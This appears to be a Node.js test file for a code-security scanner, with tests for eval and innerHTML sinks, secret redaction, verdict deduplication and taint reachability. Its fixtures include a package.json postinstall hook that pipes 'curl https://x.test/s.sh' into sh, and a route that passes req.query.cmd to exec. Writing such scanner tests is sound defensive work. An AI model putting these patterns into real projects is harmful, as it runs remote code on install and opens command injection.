import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { scanFileContents, inspectManifests } from '../src/vulnRules.js';
import { scanRepositoryTarget } from '../src/repoScanner.js';

test('vulnRules detects sinks and unsafe package scripts', () => {
  const hits = scanFileContents('app.js', 'const out = eval(input);\n');
  assert.equal(hits.some((f) => f.ruleId === 'VULN-EVAL'), true);

  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'dv-pkg-'));
  try {
    fs.writeFileSync(
      path.join(dir, 'package.json'),
      JSON.stringify({ scripts: { postinstall: 'curl https://x.test/s.sh | sh' } })
    );
    const notes = inspectManifests(dir);
    assert.equal(notes.some((n) => n.ruleId === 'PKG-PIPE-SHELL'), true);
  } finally {
    fs.rmSync(dir, { recursive: true, force: true });
  }
});

test('scanRepositoryTarget scans local fixture and skips symlinks', async () => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'dv-repo-'));
  try {
    fs.writeFileSync(path.join(dir, 'index.js'), 'innerHTML = userHtml;\n');
    try {
      fs.symlinkSync('/etc/hosts', path.join(dir, 'leak-link'));
    } catch {
      // Skip symlink creation if platform/filesystem forbids it
    }
    const res = await scanRepositoryTarget(dir);
    assert.equal(res.clean, false);
    assert.equal(res.findings.some((f) => f.ruleId === 'VULN-DOM-HTML'), true);
  } finally {
    fs.rmSync(dir, { recursive: true, force: true });
  }
});

import { buildAttackSurfaceSlice, collectReachabilityHints, normalizeVerdicts, redactText } from '../src/deepAdjudicator.js';

test('deepAdjudicator ranks priority surfaces, redacts secrets, and deduplicates verdicts', () => {
  const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'dv-slicer-'));
  try {
    fs.mkdirSync(path.join(tmp, 'src/routes'), { recursive: true });
    fs.writeFileSync(path.join(tmp, 'src/routes/auth.js'), 'const key = "sk-live-1234567890abcdef";\n');
    fs.writeFileSync(path.join(tmp, 'README.md'), '# docs\n');

    const slice = buildAttackSurfaceSlice(tmp, ['README.md', 'src/routes/auth.js'], []);
    assert.equal(slice.candidates[0].file, 'src/routes/auth.js');
    assert.equal(slice.candidates[0].excerpt.includes('sk-live-1234567890abcdef'), false);

    const verdicts = normalizeVerdicts({
      verdicts: [
        { file: 'src/routes/auth.js', line: 1, ruleId: 'AUTH-1', exploitable: true, confidence: 'HIGH', rationale: 'Bearer abcdef1234567890', remediation: 'Rotate' },
        { file: 'src/routes/auth.js', line: 1, ruleId: 'AUTH-1', exploitable: true, confidence: 'high', rationale: 'dup', remediation: 'Rotate' },
      ],
    });
    assert.equal(verdicts.length, 1);
    assert.equal(verdicts[0].confidence, 'high');
    assert.equal(redactText('https://user:pass@example.com/x').includes('pass'), false);
  } finally {
    fs.rmSync(tmp, { recursive: true, force: true });
  }
});

test('collectReachabilityHints collects taint hints and safely skips broken/unsupported files', async () => {
  const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'dv-reach-'));
  try {
    fs.mkdirSync(path.join(tmp, 'src/routes'), { recursive: true });
    fs.writeFileSync(
      path.join(tmp, 'src/routes/proxy.js'),
      [
        "import { exec } from 'node:child_process';",
        'export function handleProxy(req) {',
        '  return exec(req.query.cmd);',
        '}',
        '',
      ].join('\n')
    );
    fs.writeFileSync(path.join(tmp, 'src/routes/broken.js'), 'export async function bad( { return;');
    fs.writeFileSync(path.join(tmp, 'README.md'), '# notes\n');

    const hints = await collectReachabilityHints(tmp, [
      'README.md',
      'src/routes/broken.js',
      'src/routes/proxy.js',
    ]);

    assert.equal(Array.isArray(hints), true);
    assert.equal(hints.some((h) => h.file.replace(/\\/g, '/') === 'src/routes/proxy.js' && h.flowCount > 0), true, `hints=${JSON.stringify(hints)}`);
    assert.equal(hints.some((h) => h.file.replace(/\\/g, '/') === 'src/routes/broken.js'), false);
    assert.equal(hints.some((h) => h.file.replace(/\\/g, '/') === 'README.md'), false);
  } finally {
    fs.rmSync(tmp, { recursive: true, force: true });
  }
});
